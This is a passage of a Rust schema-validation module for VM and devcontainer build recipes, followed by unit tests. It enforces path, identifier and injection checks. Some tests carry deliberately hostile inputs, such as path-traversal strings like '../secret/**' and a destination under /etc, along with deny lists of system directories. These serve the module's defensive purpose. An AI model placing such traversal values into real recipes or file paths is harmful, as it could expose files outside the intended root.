                        "stage '{}': [[stage.host_file]].dest = '{}' is rejected \
                         (must be under /tmp/, /var/tmp/, or the user's home directory; \
                         /etc, /usr, /opt, /Applications, /Library are forbidden)",
                        stage.name, dest
                    )));
                }
            }
        }

        if let Some(finalize_script) = &self.shutdown.finalize_script {
            validate_recipe_relative_path("[shutdown].finalize_script", finalize_script, false)?;
        }

        Ok(())
    }

    fn validation_stage_entries(&self) -> Vec<(&'static str, &Stage)> {
        if self.has_explicit_stage_groups() {
            self.layer3
                .stages
                .iter()
                .map(|stage| ("layer3", stage))
                .chain(self.layer4.stages.iter().map(|stage| ("layer4", stage)))
                .collect()
        } else {
            self.stages.iter().map(|stage| ("stage", stage)).collect()
        }
    }
}

fn validate_layer3_source(recipe: &Recipe) -> Result<(), RecipeError> {
    let Some(source) = recipe.layer3_source.as_ref() else {
        return Ok(());
    };

    match source.strategy {
        Layer3SourceStrategy::DependencyFirst => {}
    }

    if !is_valid_share_tag(&source.share) {
        return Err(RecipeError::Validation(format!(
            "[layer3_source].share = '{}' must be a single-line identifier drawn from [A-Za-z0-9._-]",
            source.share
        )));
    }
    validate_layer3_checkout_destination(&source.destination)?;

    let stages = recipe.layer3_stages();
    let Some(warmup_index) = stages.iter().position(|stage| stage.name == source.warmup_through)
    else {
        return Err(RecipeError::Validation(format!(
            "[layer3_source].warmup_through references missing Layer-3 stage '{}'",
            source.warmup_through
        )));
    };

    // VM lowering evaluates `only_if` against its runtime expression context,
    // while OCI lowering currently emits every stage. Accepting a conditional
    // dependency-first graph would therefore move the checkout boundary or
    // run different finalization steps depending on the provider.
    if let Some(stage) = stages[..=warmup_index].iter().find(|stage| stage.only_if.is_some()) {
        return Err(RecipeError::Validation(format!(
            "stage '{}': dependency-first recipes do not support only_if before the checkout boundary until every provider lowering implements identical conditional-stage semantics",
            stage.name
        )));
    }

    let warmup_stage = &stages[warmup_index];
    if !warmup_stage.shares.iter().any(|share| share.tag == source.share) {
        return Err(RecipeError::Validation(format!(
            "[layer3_source].share '{}' must be declared by warmup stage '{}'",
            source.share, source.warmup_through
        )));
    }

    // The dependency-first prefix is deliberately hermetic. Its only host
    // input is the provider-materialized, read-only bounded dependency
    // context. Host files are copied into Docker layers/VMs and secrets have
    // no provider-neutral non-persistent lowering, so both fail closed here.
    for stage in &stages[..=warmup_index] {
        if !stage.host_files.is_empty() {
            return Err(RecipeError::Validation(format!(
                "stage '{}': dependency-first warmup stages may not declare [[stage.host_file]]",
                stage.name
            )));
        }
        if !stage.secrets.is_empty() {
            return Err(RecipeError::Validation(format!(
                "stage '{}': dependency-first warmup stages may not declare [[stage.secret]] without a provider-neutral non-persistent secret lowering",
                stage.name
            )));
        }
        for share in &stage.shares {
            if share.tag != source.share || share.host != "." || share.mode != "ro" {
                return Err(RecipeError::Validation(format!(
                    "stage '{}': dependency-first warmup stages may only declare the bounded read-only share '{}' (host = \".\", mode = \"ro\")",
                    stage.name, source.share
                )));
            }
        }
    }

    let mut matching_share_count = 0usize;
    for stage in recipe.execution_stages() {
        for share in &stage.shares {
            if share.tag != source.share {
                continue;
            }
            matching_share_count += 1;
            if share.host != "." || share.mode != "ro" {
                return Err(RecipeError::Validation(format!(
                    "[layer3_source].share '{}' must use host = \".\" and mode = \"ro\" in stage '{}'",
                    source.share, stage.name
                )));
            }
        }
    }
    if matching_share_count == 0 {
        return Err(RecipeError::Validation(format!(
            "[layer3_source].share '{}' is not declared by a Layer-3 stage",
            source.share
        )));
    }

    if stages[..=warmup_index].iter().all(|stage| stage.cache_key_inputs.is_empty()) {
        return Err(RecipeError::Validation(format!(
            "[layer3_source] dependency-first warmup through '{}' requires at least one declared cache_key_inputs entry",
            source.warmup_through
        )));
    }
    if recipe.has_explicit_stage_groups() {
        // Explicit recipes may retain the original in-Layer-3 checkout
        // boundary by declaring post-warmup Layer-3 stages. A warmup that ends
        // Layer 3 opts into the separately published dependency artifact and
        // therefore requires a Layer-4 consumer.
        if warmup_index + 1 == stages.len() && recipe.layer4_stages().is_empty() {
            return Err(RecipeError::Validation(
                "dependency-only explicit Layer 3 requires at least one Layer-4 stage after the checkout boundary"
                    .to_string(),
            ));
        }
    } else if warmup_index + 1 >= stages.len() {
        return Err(RecipeError::Validation(format!(
            "[layer3_source].warmup_through '{}' must be followed by at least one legacy Layer-3 stage that verifies or finalizes the materialized checkout",
            source.warmup_through
        )));
    }

    Ok(())
}

/// `destination` names a path *inside the guest* (a Linux container or VM), so it
/// must be judged by POSIX rules on every host. `std::path` is host-flavored:
/// on Windows `Path::new("/workspaces/foo").is_absolute()` is `false`, because
/// Windows demands a prefix (`C:`) in addition to a root, and `Component::Prefix`
/// never appears in a `/`-rooted string there either. Validating with `Path` thus
/// rejected every legitimate guest destination on a Windows host.
///
/// The rules below are the same contract expressed on the string directly, which
/// is also strictly host-independent: a leading `/`, no backslash, no empty or
/// `.`/`..` component, no trailing slash, no control characters. A Windows-style
/// `C:/x` fails the leading-`/` rule, as it did before via `!is_absolute()`.
fn validate_layer3_checkout_destination(destination: &str) -> Result<(), RecipeError> {
    let is_normalized_absolute_posix = destination.starts_with('/')
        && !destination.contains('\\')
        && !destination.contains("//")
        && !destination.ends_with('/')
        && !destination.chars().any(char::is_control)
        && !destination
            .split('/')
            .any(|component| matches!(component, "." | ".."));
    if !is_normalized_absolute_posix {
        return Err(RecipeError::Validation(format!(
            "[layer3_source].destination = '{destination}' must be a normalized absolute POSIX path"
        )));
    }

    if matches!(
        destination,
        "/" | "/bin"
            | "/boot"
            | "/dev"
            | "/etc"
            | "/home"
            | "/mnt"
            | "/nix"
            | "/opt"
            | "/proc"
            | "/root"
            | "/run"
            | "/sbin"
            | "/sys"
            | "/tmp"
            | "/usr"
            | "/var"
            | "/workspaces"
    ) {
        return Err(RecipeError::Validation(format!(
            "[layer3_source].destination = '{destination}' is too broad for a disposable project checkout"
        )));
    }

    Ok(())
}

fn validate_base_flavor(base: &BaseRef) -> Result<(), RecipeError> {
    let Some(flavor) = base.flavor else {
        return Ok(());
    };
    if !base.family.starts_with("linux-") {
        return Ok(());
    }

    let compatible = match flavor {
        BaseFlavor::Nixos => base.family.starts_with("linux-nixos-"),
        BaseFlavor::Ubuntu => {
            base.family.starts_with("linux-ubuntu-") || base.family.starts_with("linux-debian-")
        }
        BaseFlavor::Hybrid => base.family.starts_with("linux-ubuntu-"),
    };

    if compatible {
        return Ok(());
    }

    let expected = match flavor {
        BaseFlavor::Nixos => "linux-nixos-*",
        BaseFlavor::Ubuntu => "linux-ubuntu-* or linux-debian-*",
        BaseFlavor::Hybrid => "linux-ubuntu-*",
    };
    Err(RecipeError::Validation(format!(
        "base.flavor '{flavor:?}' is incompatible with base.family '{}'; expected {expected}",
        base.family
    )))
}

fn validate_base_resources(base: &BaseRef) -> Result<(), RecipeError> {
    for (field, value) in [
        ("base.cpus", base.cpus),
        ("base.memory_mb", base.memory_mb),
        ("base.disk_gb", base.disk_gb),
    ] {
        if value == Some(0) {
            return Err(RecipeError::Validation(format!(
                "{field} must be greater than zero when set"
            )));
        }
    }
    Ok(())
}

fn deserialize_base_image<'de, D>(deserializer: D) -> Result<String, D::Error>
where
    D: serde::Deserializer<'de>,
{
    let value = String::deserialize(deserializer)?;
    if is_safe_single_line_base_image(&value) {
        Ok(value)
    } else {
        Err(serde::de::Error::custom(format!(
            "base.image must be 1 to 4096 bytes and contain no control or \
             Unicode line-separator characters; got {value:?}"
        )))
    }
}

fn deserialize_stage_name<'de, D>(deserializer: D) -> Result<String, D::Error>
where
    D: serde::Deserializer<'de>,
{
    let value = String::deserialize(deserializer)?;
    if is_valid_stage_name(&value) {
        Ok(value)
    } else {
        Err(serde::de::Error::custom(format!(
            "stage name must be 1 to 64 ASCII characters drawn from \
             [A-Za-z0-9._-], and must not be '.' or '..'; got {value:?}"
        )))
    }
}

/// Validate the backend-dependent shape of `[base].image`.
///
/// VM backends accept provider aliases, URLs, POSIX qcow2 paths, and Windows
/// VHDX paths, so their common security boundary is deliberately limited to a
/// non-empty, single-line value. Devcontainer images are rendered unquoted in
/// `FROM` and therefore must also be one conservative Docker image token.
fn validate_base_image(base: &BaseRef) -> Result<(), RecipeError> {
    if !is_safe_single_line_base_image(&base.image) {
        return Err(RecipeError::Validation(format!(
            "base.image must be 1 to 4096 bytes and contain no control or \
             Unicode line-separator characters; got {:?}",
            base.image
        )));
    }
    if base.kind == BaseKind::Devcontainer && !is_valid_devcontainer_image(&base.image) {
        return Err(RecipeError::Validation(format!(
            "devcontainer base.image {:?} must be a single Docker image reference \
             token drawn from [A-Za-z0-9._:/@+\\[\\]-]; whitespace, backslashes, \
             control characters, and Dockerfile syntax are rejected",
            base.image
        )));
    }
    Ok(())
}

/// Common image-reference boundary shared by all VM and container backends.
fn is_safe_single_line_base_image(value: &str) -> bool {
    !value.is_empty()
        && value.len() <= 4096
        && value
            .chars()
            .all(|ch| !ch.is_control() && !matches!(ch, '\u{2028}' | '\u{2029}'))
}

/// A Docker image reference that is safe to interpolate after `FROM`.
///
/// This intentionally validates the token boundary rather than trying to
/// duplicate Docker's full, evolving distribution-reference grammar. Docker
/// remains responsible for rejecting structurally invalid references.
fn is_valid_devcontainer_image(value: &str) -> bool {
    is_safe_single_line_base_image(value)
        && value.len() <= 512
        && value.chars().all(|ch| {
            ch.is_ascii_alphanumeric()
                || matches!(ch, '.' | '_' | '-' | ':' | '/' | '@' | '+' | '[' | ']')
        })
}

/// Conservative identifier accepted for all legacy, Layer-3, and Layer-4
/// stage names.
///
/// The name is rendered into Dockerfile comments, `COPY` destinations, and
/// `RUN` paths. Keeping it to one path-component-safe token blocks both
/// Dockerfile directive injection and path manipulation.
fn is_valid_stage_name(value: &str) -> bool {
    !value.is_empty()
        && value.len() <= 64
        && !matches!(value, "." | "..")
        && value
            .chars()
            .all(|ch| ch.is_ascii_alphanumeric() || matches!(ch, '_' | '-' | '.'))
}

fn is_valid_env_name(name: &str) -> bool {
    let mut chars = name.chars();
    let Some(first) = chars.next() else {
        return false;
    };
    if !(first.is_ascii_alphabetic() || first == '_') {
        return false;
    }
    chars.all(|ch| ch.is_ascii_alphanumeric() || ch == '_')
}

/// Conservative single-line user identifier accepted in `[[stage]].user`.
///
/// The value flows unquoted into Dockerfile `USER` and `COPY --chown=`
/// directives and into the docker exec user flag for the VM dispatch
/// path. Restrict to `name[:name]` (or numeric UID[:GID]) drawn from
/// `[A-Za-z0-9._-]` to block control-character / shell-metacharacter
/// injection through this field.
fn is_valid_stage_user(value: &str) -> bool {
    if value.is_empty() || value.len() > 64 {
        return false;
    }
    let parts: Vec<&str> = value.splitn(2, ':').collect();
    parts.iter().all(|part| {
        !part.is_empty()
            && part
                .chars()
                .all(|ch| ch.is_ascii_alphanumeric() || ch == '_' || ch == '-' || ch == '.')
    })
}

/// Conservative single-line mount-tag identifier accepted in
/// `[[stage.share]].tag`.
///
/// The value flows unquoted into Dockerfile `WORKDIR /mnt/{tag}` and
/// `COPY ... /mnt/{tag}` directives and into mount-namespace guest
/// paths. Restrict to `[A-Za-z0-9._-]` so a tag cannot smuggle path
/// separators, whitespace, newlines, or shell metacharacters.
fn is_valid_share_tag(value: &str) -> bool {
    if value.is_empty() || value.len() > 64 {
        return false;
    }
    // Special-case `.` and `..` so a tag cannot impersonate a path
    // component when interpolated into `/mnt/{tag}`.
    if value == "." || value == ".." {
        return false;
    }
    value
        .chars()
        .all(|ch| ch.is_ascii_alphanumeric() || ch == '_' || ch == '-' || ch == '.')
}

fn validate_recipe_relative_path(
    field: &str,
    value: &str,
    allow_current_dir: bool,
) -> Result<(), RecipeError> {
    if value.is_empty() {
        return Err(RecipeError::Validation(format!(
            "{field} must be a non-empty recipe-relative path"
        )));
    }
    if value.contains('\\') {
        return Err(RecipeError::Validation(format!(
            "{field} = '{value}' must use POSIX '/' separators and stay under the recipe root"
        )));
    }

    let mut has_normal_component = false;
    for component in Path::new(value).components() {
        match component {
            Component::Normal(_) => has_normal_component = true,
            Component::CurDir => {}
            Component::ParentDir | Component::RootDir | Component::Prefix(_) => {
                return Err(RecipeError::Validation(format!(
                    "{field} = '{value}' must stay under the recipe root and must not contain \
                     absolute paths or '..' components"
                )));
            }
        }
    }

    if !allow_current_dir && !has_normal_component {
        return Err(RecipeError::Validation(format!(
            "{field} = '{value}' must name a file under the recipe root"
        )));
    }

    Ok(())
}

/// Per-spec §"Secret + host-file hygiene": dest paths must be under
/// `/tmp/`, `/var/tmp/`, or the stage user's home; reject the obvious
/// "this will leak into the image" prefixes.
fn is_permitted_host_file_dest(dest: &str) -> bool {
    if dest.starts_with("/tmp/") || dest.starts_with("/var/tmp/") {
        return true;
    }
    if dest.starts_with("/home/") || dest.starts_with("/Users/") || dest.starts_with("~") {
        return true;
    }
    let forbidden = [
        "/etc/",
        "/usr/",
        "/opt/",
        "/Applications/",
        "/Library/",
        "/bin/",
        "/sbin/",
        "/boot/",
    ];
    if forbidden.iter().any(|p| dest.starts_with(p)) {
        return false;
    }
    // Anything else is also rejected.
    false
}

// ---------------------------------------------------------------------------
// Tests
// ---------------------------------------------------------------------------

#[cfg(test)]
mod tests {
    use super::*;
    use std::any::Any;
    use std::fs::File;
    use std::io::Write as _;
    use std::panic::{AssertUnwindSafe, catch_unwind};
    use std::time::{SystemTime, UNIX_EPOCH};

    fn run_logged_schema_test(name: &str, test: impl FnOnce(&mut File) -> anyhow::Result<()>) {
        let log_root = Path::new(env!("CARGO_MANIFEST_DIR"))
            .join("../../target/test-logs/ah-vm-recipe/schema");
        fs::create_dir_all(&log_root).expect("create M68 schema test log directory");
        let nonce = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .expect("system clock before Unix epoch")
            .as_nanos();
        let log_path = log_root.join(format!("{name}-{}-{nonce}.log", std::process::id()));
        let mut log = File::create(&log_path).expect("create M68 schema test log");
        match catch_unwind(AssertUnwindSafe(|| test(&mut log))) {
            Ok(Ok(())) => {}
            Ok(Err(error)) => {
                writeln!(log, "failure={error:#}").ok();
                log.flush().ok();
                let bytes = fs::metadata(&log_path).map(|metadata| metadata.len()).unwrap_or(0);
                panic!(
                    "{error:#}; full test log: {} ({bytes} bytes)",
                    log_path.display()
                );
            }
            Err(payload) => {
                let message = schema_panic_message(payload.as_ref()).to_string();
                writeln!(log, "panic={message}").ok();
                log.flush().ok();
                let bytes = fs::metadata(&log_path).map(|metadata| metadata.len()).unwrap_or(0);
                panic!(
                    "{message}; full test log: {} ({bytes} bytes)",
                    log_path.display()
                );
            }
        }
    }

    fn schema_panic_message(payload: &(dyn Any + Send)) -> &str {
        payload
            .downcast_ref::<&str>()
            .copied()
            .or_else(|| payload.downcast_ref::<String>().map(String::as_str))
            .unwrap_or("non-string panic payload")
    }

    /// The full agent-harbor example from
    /// `specs/Public/Project-VM-Recipes.md §"Complete example: agent-harbor"`.
    /// Used to anchor the schema against the canonical worked example.
    const AGENT_HARBOR_RECIPE: &str = r#"
[recipe]
name = "agent-harbor"
description = "Nix devshell + FSKit ext + cargo test binaries pre-warmed"
output_image_pattern = "ah-{family}-{project}"
maintainers = ["agent-harbor-devs@metacraft.dev"]

[base]
image = "ah-macos-tahoe-latest"
family = "macos-tahoe"
min_ah_version = "1.6.0"

[[stage]]
name = "bootstrap-from-host-share"
script = "scripts/dev-vm/stages/agent-harbor-bootstrap.sh"
user = "admin"
only_if = "platform == \"macos\""
timeout_secs = 7200

cache_key_inputs = [
  "flake.lock",
  "flake.nix",
  "Cargo.lock",
  "yarn.lock",
  "scripts/dev-vm/stages/agent-harbor-bootstrap.sh",
  "scripts/dev-vm/stages/agent-harbor-project-common.sh",
  "crates/agentfs-fskit-extension/**",
]

[stage.env]
APPLE_DEVELOPMENT_TEAM = "22N368X833"
APPLE_PROVISIONING_PROFILE = "Agent_Harbor_Development"

[[stage.secret]]
host_env = "CODESIGN_IDENTITY"
expose_as = "CODESIGN_IDENTITY"

[[stage.secret]]
host_env = "CSC_NAME"
expose_as = "CSC_NAME"
optional = true

[[stage.secret]]
host_file = "~/.ah-codesign-p12-password"
expose_as = "AH_CODESIGN_P12_PASSWORD"

[[stage.host_file]]
source = "${AH_CODESIGN_P12}"
dest = "/tmp/apple-dev.p12"
mode = "0600"

[[stage.share]]
host = "."
tag = "host-ah"
mode = "ro"

[[stage]]
name = "build-test-binaries"
script = "scripts/dev-vm/build-rust-test-binaries.sh"
user = "admin"
timeout_secs = 3600

cache_key_inputs = [
  "Cargo.lock",
  "crates/**/Cargo.toml",
  "scripts/dev-vm/build-rust-test-binaries.sh",
]

[output]
tags = ["latest"]
retention = { keep_count = 3, keep_for = "14d" }

[shutdown]
graceful_timeout_secs = 90
"#;

    #[test]
    fn parses_agent_harbor_example() {
        let recipe = Recipe::from_str(AGENT_HARBOR_RECIPE).expect("parse agent-harbor example");
        assert_eq!(recipe.recipe.name, "agent-harbor");
        assert_eq!(recipe.base.family, "macos-tahoe");
        assert_eq!(recipe.stages.len(), 2);

        let first = &recipe.stages[0];
        assert_eq!(first.name, "bootstrap-from-host-share");
        assert_eq!(first.user.as_deref(), Some("admin"));
        assert_eq!(first.only_if.as_deref(), Some("platform == \"macos\""));
        assert_eq!(first.timeout_secs, 7200);
        assert_eq!(first.cache_key_inputs.len(), 7);
        assert_eq!(first.secrets.len(), 3);
        assert_eq!(first.host_files.len(), 1);
        assert_eq!(first.shares.len(), 1);
        assert_eq!(
            first.env.0.get("APPLE_DEVELOPMENT_TEAM").map(String::as_str),
            Some("22N368X833")
        );

        let second = &recipe.stages[1];
        assert_eq!(second.name, "build-test-binaries");
        assert_eq!(second.timeout_secs, 3600);

        assert_eq!(recipe.output.tags, vec!["latest".to_string()]);
        let retention = recipe.output.retention.as_ref().expect("retention present");
        assert_eq!(retention.keep_count, Some(3));
        assert_eq!(retention.keep_for.as_deref(), Some("14d"));

        assert_eq!(recipe.shutdown.graceful_timeout_secs, 90);
    }

    #[test]
    fn test_recipe_ir_separates_layer3_and_layer4_stages() {
        let layered = r#"
[recipe]
name = "demo"
description = "layered"
output_image_pattern = "ah-{family}-{project}"

[base]
image = "ah-linux-nixos-base"
family = "linux-nixos-24.11"

[[layer3.stage]]
name = "project-image"
script = "stages/l3-repair.sh"

[layer3.stage.idempotence.check]
script = "stages/l3-check.sh"

[layer3.stage.idempotence.repair]
script = "stages/l3-repair.sh"

[layer3.stage.idempotence.verify]
script = "stages/l3-verify.sh"

[[layer4.stage]]
name = "starting-point"
script = "stages/l4-repair.sh"

[layer4.stage.idempotence.check]
script = "stages/l4-check.sh"

[layer4.stage.idempotence.repair]
script = "stages/l4-repair.sh"

[layer4.stage.idempotence.verify]
script = "stages/l4-verify.sh"

[output]
tags = ["latest"]
"#;
        let recipe = Recipe::from_str(layered).expect("layered recipe parses");
        assert!(
            recipe.stages.is_empty(),
            "new IR should not use legacy [[stage]]"
        );
        assert_eq!(
            recipe
                .layer3_stages()
                .iter()
                .map(|stage| stage.name.as_str())
                .collect::<Vec<_>>(),
            vec!["project-image"]
        );
        assert_eq!(
            recipe
                .layer4_stages()
                .iter()
                .map(|stage| stage.name.as_str())
                .collect::<Vec<_>>(),
            vec!["starting-point"]
        );
        assert_eq!(
            recipe
                .execution_stages()
                .into_iter()
                .map(|stage| stage.name.as_str())
                .collect::<Vec<_>>(),
            vec!["project-image", "starting-point"]
        );

        let plan = crate::cloud::plan_cloud_vm_build(&recipe).expect("cloud plan");
        assert_eq!(plan.stages.len(), 2);
        assert_eq!(plan.stages[0].layer, crate::cloud::RecipeLayer::Layer3);
        assert_eq!(plan.stages[1].layer, crate::cloud::RecipeLayer::Layer4);
        assert_eq!(
            plan.stages[0].check_script.as_deref(),
            Some("stages/l3-check.sh")
        );
        assert_eq!(plan.stages[0].repair_script, "stages/l3-repair.sh");
        assert_eq!(
            plan.stages[0].verify_script.as_deref(),
            Some("stages/l3-verify.sh")
        );

        let ambiguous = layered.replace(
            "[output]\ntags = [\"latest\"]",
            r#"
[[stage]]
name = "legacy"
script = "stages/legacy.sh"

[output]
tags = ["latest"]
"#,
        );
        let err = Recipe::from_str(&ambiguous).expect_err("mixed legacy and explicit groups");
        assert!(
            err.to_string().contains("cannot mix legacy top-level [[stage]]"),
            "unexpected error: {err}"
        );
    }

    #[test]
    fn rejects_unknown_field_at_top_level() {
        let bad = r#"
[recipe]
name = "x"
description = "y"
output_image_pattern = "z"

[base]
image = "img"
family = "macos-tahoe"

[output]
tags = ["latest"]

bogus = "nope"
"#;
        let err = Recipe::from_str(bad).expect_err("should reject unknown field");
        let msg = format!("{err}");
        assert!(
            msg.contains("bogus") || msg.contains("unknown"),
            "got: {msg}"
        );
    }

    #[test]
    fn parse_error_diagnostic_preserves_location_and_escapes_source_controls() {
        let malformed = r#"
[recipe]
name = "demo"
description = "unterminated
"#;

        let err = Recipe::from_str(malformed).expect_err("malformed TOML must fail");
        let RecipeError::Parse(source) = &err else {
            panic!("expected parser error, got: {err:?}");
        };
        assert!(
            source.span().is_some(),
            "underlying TOML error must retain its source span"
        );
        assert!(
            std::error::Error::source(&err).is_some(),
            "RecipeError must retain the TOML error as its source"
        );

        let message = err.to_string();
        assert!(
            message.contains("TOML parse error at line"),
            "line context was discarded: {message:?}"
        );
        assert!(
            message.contains("column") && message.contains("description"),
            "column or source excerpt was discarded: {message:?}"
        );
        assert!(
            message.contains("\\n"),
            "diagnostic structure must be retained in escaped form: {message:?}"
        );
        assert!(
            message
                .chars()
                .all(|ch| { !ch.is_control() && !matches!(ch, '\u{2028}' | '\u{2029}') }),
            "diagnostic contains a raw source control character: {message:?}"
        );
    }

    #[test]
    fn rejects_unknown_stage_field() {
        let bad = r#"
[recipe]
name = "x"
description = "y"
output_image_pattern = "z"

[base]
image = "img"
family = "macos-tahoe"

[[stage]]
name = "s"
script = "x.sh"
unknown_stage_field = 42

[output]
tags = ["latest"]
"#;
        let err = Recipe::from_str(bad).expect_err("should reject unknown stage field");
        let msg = format!("{err}");
        assert!(
            msg.contains("unknown_stage_field") || msg.contains("unknown"),
            "got: {msg}"
        );
    }

    #[test]
    fn rejects_invalid_stage_env_key() {
        let bad = r#"
[recipe]
name = "x"
description = "y"
output_image_pattern = "z"

[base]
image = "img"
family = "macos-tahoe"

[[stage]]
name = "s"
script = "x.sh"

[stage.env]
"AH PROJECT ROOT" = "/tmp/project"

[output]
tags = ["latest"]
"#;
        let err = Recipe::from_str(bad).expect_err("should reject invalid env key");
        let msg = format!("{err}");
        assert!(msg.contains("AH PROJECT ROOT"), "got: {msg}");
    }

    #[test]
    fn rejects_duplicate_stage_names() {
        let bad = r#"
[recipe]
name = "x"
description = "y"
output_image_pattern = "z"

[base]
image = "img"
family = "macos-tahoe"

[[stage]]
name = "dup"
script = "a.sh"

[[stage]]
name = "dup"
script = "b.sh"

[output]
tags = ["latest"]
"#;
        let err = Recipe::from_str(bad).expect_err("should reject duplicate names");
        let msg = format!("{err}");
        assert!(msg.contains("unique"), "got: {msg}");
    }

    #[test]
    fn rejects_secret_without_source() {
        let bad = r#"
[recipe]
name = "x"
description = "y"
output_image_pattern = "z"

[base]
image = "img"
family = "macos-tahoe"

[[stage]]
name = "s"
script = "a.sh"

[[stage.secret]]
expose_as = "FOO"

[output]
tags = ["latest"]
"#;
        let err = Recipe::from_str(bad).expect_err("should reject sourceless secret");
        let msg = format!("{err}");
        assert!(
            msg.contains("host_env") || msg.contains("host_file"),
            "got: {msg}"
        );
    }

    #[test]
    fn rejects_secret_with_both_sources() {
        let bad = r#"
[recipe]
name = "x"
description = "y"
output_image_pattern = "z"

[base]
image = "img"
family = "macos-tahoe"

[[stage]]
name = "s"
script = "a.sh"

[[stage.secret]]
host_env = "X"
host_file = "/tmp/x"
expose_as = "FOO"

[output]
tags = ["latest"]
"#;
        let err = Recipe::from_str(bad).expect_err("should reject dual-source secret");
        let msg = format!("{err}");
        assert!(msg.contains("not both"), "got: {msg}");
    }

    /// SC10: a recipe with `[base] kind = "devcontainer"` round-trips.
    /// Recipes WITHOUT `kind` default to `BaseKind::Vm` (back-compat).
    #[test]
    fn devcontainer_recipe_parses_with_base_kind() {
        let dc = r#"
[recipe]
name = "demo-dc"
description = "tiny devcontainer recipe"
output_image_pattern = "ah-{family}-{project}"

[base]
kind = "devcontainer"
image = "debian:12-slim"
family = "linux-debian-12"
flavor = "ubuntu"

[[stage]]
name = "install-curl"
script = "stages/install-curl.sh"

[output]
tags = ["latest"]
"#;
        let recipe = Recipe::from_str(dc).expect("parse devcontainer recipe");
        assert_eq!(recipe.base.kind, BaseKind::Devcontainer);
        assert_eq!(recipe.base.image, "debian:12-slim");
        assert_eq!(recipe.base.family, "linux-debian-12");
        assert_eq!(recipe.base.flavor, Some(BaseFlavor::Ubuntu));

        // The default kind for a recipe omitting `kind` is Vm.
        let vm = r#"
[recipe]
name = "demo-vm"
description = "tiny vm recipe"
output_image_pattern = "ah-{family}-{project}"

[base]
image = "ah-macos-tahoe-latest"
family = "macos-tahoe"

[output]
tags = ["latest"]
"#;
        let recipe = Recipe::from_str(vm).expect("parse vm recipe");
        assert_eq!(recipe.base.kind, BaseKind::Vm);
        assert_eq!(recipe.base.flavor, None);
    }

    #[test]
    fn devcontainer_recipe_accepts_nixos_flavor() {
        let dc = r#"
[recipe]
name = "agent-harbor"
description = "project devcontainer"
output_image_pattern = "ah-{family}-{project}"

[base]
kind = "devcontainer"
image = "agent-harbor-agents-base-nixos:latest"
family = "linux-nixos-24.11"
flavor = "nixos"

[[stage]]
name = "agent-harbor-devcontainer-bootstrap"
script = "scripts/dev-vm/stages/agent-harbor-devcontainer-bootstrap.sh"
user = "agent"

[output]
tags = ["latest"]
"#;
        let recipe = Recipe::from_str(dc).expect("parse nixos devcontainer recipe");
        assert_eq!(recipe.base.kind, BaseKind::Devcontainer);
        assert_eq!(recipe.base.flavor, Some(BaseFlavor::Nixos));
    }

    #[test]
    fn devcontainer_rejects_local_vm_image_build_bootstrap_policy() {
        run_logged_schema_test("devcontainer-rejects-vm-bootstrap-policy", |log| {
            let recipe = r#"
[recipe]
name = "agent-harbor"
description = "project devcontainer"
output_image_pattern = "ah-{family}-{project}"

[base]
kind = "devcontainer"
image = "agent-harbor-agents-base-nixos:latest"
family = "linux-nixos-24.11"
bootstrap_carrier_policy = "allow-missing-for-local-image-build"

[output]
tags = ["latest"]
"#;
            let error = Recipe::from_str(recipe)
                .expect_err("devcontainers cannot select a VM first-boot exception");
            writeln!(log, "error={error}")?;
            assert!(
                error.to_string().contains("bootstrap_carrier_policy is VM-only"),
                "unexpected validation error: {error}"
            );
            Ok(())
        });
    }

    #[test]
    fn rejects_incompatible_linux_base_flavor() {
        let bad = r#"
[recipe]
name = "bad"
description = "bad flavor"
output_image_pattern = "ah-{family}-{project}"

[base]
kind = "devcontainer"
image = "agent-harbor-agents-base-ubuntu:latest"
family = "linux-nixos-24.11"
flavor = "ubuntu"

[output]
tags = ["latest"]
"#;
        let err = Recipe::from_str(bad).expect_err("should reject incompatible flavor");
        let msg = format!("{err}");
        assert!(msg.contains("incompatible"), "got: {msg}");
    }

    #[test]
    fn rejects_unknown_base_flavor_value() {
        let bad = r#"
[recipe]
name = "bad"
description = "unknown flavor"
output_image_pattern = "ah-{family}-{project}"

[base]
kind = "devcontainer"
image = "agent-harbor-agents-base-nixos:latest"
family = "linux-nixos-24.11"
flavor = "nixox"

[output]
tags = ["latest"]
"#;
        let err = Recipe::from_str(bad).expect_err("should reject unknown flavor");
        let msg = format!("{err}");
        assert!(
            msg.contains("unknown variant") || msg.contains("nixox"),
            "got: {msg}"
        );
    }

    #[test]
    fn rejects_host_file_dest_under_etc() {
        let bad = r#"
[recipe]
name = "x"
description = "y"
output_image_pattern = "z"

[base]
image = "img"
family = "macos-tahoe"

[[stage]]
name = "s"
script = "a.sh"

[[stage.host_file]]
source = "x"
dest = "/etc/apple-dev.p12"

[output]
tags = ["latest"]
"#;
        let err = Recipe::from_str(bad).expect_err("should reject /etc dest");
        let msg = format!("{err}");
        assert!(msg.contains("/etc"), "got: {msg}");
    }

    #[test]
    fn rejects_recipe_relative_path_traversal() {
        let bad_script = r#"
[recipe]
name = "x"
description = "y"
output_image_pattern = "z"

[base]
image = "img"
family = "macos-tahoe"

[[stage]]
name = "s"
script = "../outside.sh"

[output]
tags = ["latest"]
"#;
        let err = Recipe::from_str(bad_script).expect_err("should reject script traversal");
        let msg = format!("{err}");
        assert!(msg.contains("script"), "got: {msg}");
        assert!(msg.contains("recipe root"), "got: {msg}");

        let bad_share = r#"
[recipe]
name = "x"
description = "y"
output_image_pattern = "z"

[base]
image = "img"
family = "macos-tahoe"

[[stage]]
name = "s"
script = "stage.sh"

[[stage.share]]
host = "../outside"
tag = "host"
mode = "ro"

[output]
tags = ["latest"]
"#;
        let err = Recipe::from_str(bad_share).expect_err("should reject share traversal");
        let msg = format!("{err}");
        assert!(msg.contains("[[stage.share]].host"), "got: {msg}");

        let bad_cache_input = r#"
[recipe]
name = "x"
description = "y"
output_image_pattern = "z"

[base]
image = "img"
family = "macos-tahoe"

[[stage]]
name = "s"
script = "stage.sh"
cache_key_inputs = ["../secret/**"]

[output]
tags = ["latest"]
"#;
        let err =
            Recipe::from_str(bad_cache_input).expect_err("should reject cache input traversal");
        let msg = format!("{err}");
        assert!(msg.contains("cache_key_inputs"), "got: {msg}");

        let bad_finalize = r#"
[recipe]
name = "x"
description = "y"
output_image_pattern = "z"

[base]
image = "img"
family = "macos-tahoe"

[[stage]]
name = "s"
script = "stage.sh"

[output]
tags = ["latest"]

[shutdown]
finalize_script = "../finalize.sh"
"#;
        let err = Recipe::from_str(bad_finalize).expect_err("should reject finalize traversal");
        let msg = format!("{err}");
        assert!(msg.contains("finalize_script"), "got: {msg}");
    }

    #[test]
    fn accepts_current_directory_stage_share() {
